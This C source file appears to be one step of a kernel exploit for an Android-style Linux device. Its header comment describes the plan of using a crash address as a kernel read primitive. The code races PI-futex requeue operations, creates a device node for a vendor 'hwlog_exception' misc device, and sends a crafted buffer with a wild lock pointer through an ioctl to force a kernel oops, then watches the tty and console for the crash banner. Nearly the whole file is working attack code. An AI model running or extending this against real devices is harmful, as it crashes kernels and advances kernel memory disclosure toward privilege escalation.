/* Does a real OOPS banner become readable from /dev/ttyAMA0 or /dev/console?
 *
 * This is the last unknown in the "crash address as a read primitive" plan:
 * rb_erase_cached faults at *(P)+off, so the fault address encodes the 8 bytes
 * we probed.  If we could read that address back at uid 2000, we would have a
 * real kernel read primitive.  /dev/kmsg is EPERM there, but the console and
 * tty both OPEN successfully -- the question is whether console OUTPUT ever
 * enters the tty's read queue (normally it does not: read() returns bytes
 * arriving from outside, not bytes the kernel wrote out).
 *
 * Test runs as root with panic_on_oops=0 so the machine survives; if the tty
 * does not carry the banner even here, it certainly will not at uid 2000.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/sysmacros.h>
#include <sys/wait.h>
#include <termios.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

#define EREC_WRITE_EVENT 0xad01
#define WAITER_OFF       0x380

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_go, g_did_ioctl;
static int g_fd = -1;
static unsigned char g_buf[1288] __attribute__((aligned(64)));

static void *thread_owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);

    while (!g_go) __asm__ __volatile__("yield" ::: "memory");
    ioctl(g_fd, EREC_WRITE_EVENT, g_buf);
    g_did_ioctl = 1;
    for (;;) __asm__ __volatile__("yield" ::: "memory");
    return NULL;
}

static void fault_once(void)
{
    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;

    FILE *f = fopen("/proc/misc", "r");
    int minor = -1;
    if (f) { char l[256]; while (fgets(l, sizeof l, f))
             if (strstr(l, "hwlog_exception")) sscanf(l, "%d", &minor); fclose(f); }
    if (minor < 0) _exit(3);
    mknod("/tmp/hwlog_exc", S_IFCHR|0666, makedev(10, minor));
    g_fd = open("/tmp/hwlog_exc", O_RDWR);
    if (g_fd < 0) _exit(4);

    memset(g_buf, 0, sizeof g_buf);
    /* a wild lock value guarantees an unmapped dereference -> OOPS banner */
    *(uint64_t *)(g_buf + WAITER_OFF + 0x38) = 0xdead0000dead0000ull;
    *(uint32_t *)(g_buf + WAITER_OFF + 0x40) = 139;

    pthread_t t, o;
    pthread_create(&o, NULL, thread_owner, NULL);
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    usleep(40000);
    futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    g_go = 1;
    for (int i = 0; i < 600 && !g_did_ioctl; i++) usleep(5000);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    syscall(__NR_sched_setattr, g_tid, &a, 0);
    for (;;) pause();
}

static int open_tty(const char *path)
{
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0) { printf("[oc] open %s: %s\n", path, strerror(errno)); return -1; }
    struct termios tio;
    if (tcgetattr(fd, &tio) == 0) { cfmakeraw(&tio); tcsetattr(fd, TCSANOW, &tio); }
    return fd;
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);

    int sfd = open("/proc/sys/kernel/panic_on_oops", O_WRONLY);
    if (sfd >= 0) { write(sfd, "0\n", 2); close(sfd); }
    printf("[oc] panic_on_oops=0, uid=%d\n", getuid());

    int fd1 = open_tty("/dev/ttyAMA0");
    int fd2 = open_tty("/dev/console");
    printf("[oc] ttyAMA0 fd=%d console fd=%d\n", fd1, fd2);

    char b[4096];
    while (read(fd1, b, sizeof b - 1) > 0) { }
    while (read(fd2, b, sizeof b - 1) > 0) { }
    printf("[oc] queues drained\n");
    fflush(stdout);

    pid_t c = fork();
    if (c == 0) { fault_once(); _exit(0); }
    printf("[oc] child pid=%d faulting now, polling tty for banner\n", c);
    fflush(stdout);

    int seen = 0;
    for (int i = 0; i < 400 && !seen; i++) {
        struct pollfd pf[2] = { {fd1, POLLIN, 0}, {fd2, POLLIN, 0} };
        if (poll(pf, 2, 100) > 0) {
            for (int k = 0; k < 2; k++) {
                if (!(pf[k].revents & POLLIN)) continue;
                ssize_t n = read(pf[k].fd, b, sizeof b - 1);
                if (n <= 0) continue;
                b[n] = 0;
                printf("[oc] fd%d got %zd bytes: %.160s\n", k ? fd2 : fd1, n, b);
                if (strstr(b, "Unable to handle") || strstr(b, "Internal error"))
                    seen = 1;
                fflush(stdout);
            }
        }
    }
    printf("[oc] banner seen on tty: %d\n", seen);

    kill(c, SIGKILL);
    int st = 0;
    waitpid(c, &st, 0);
    printf("[oc] done\n");
    return 0;
}
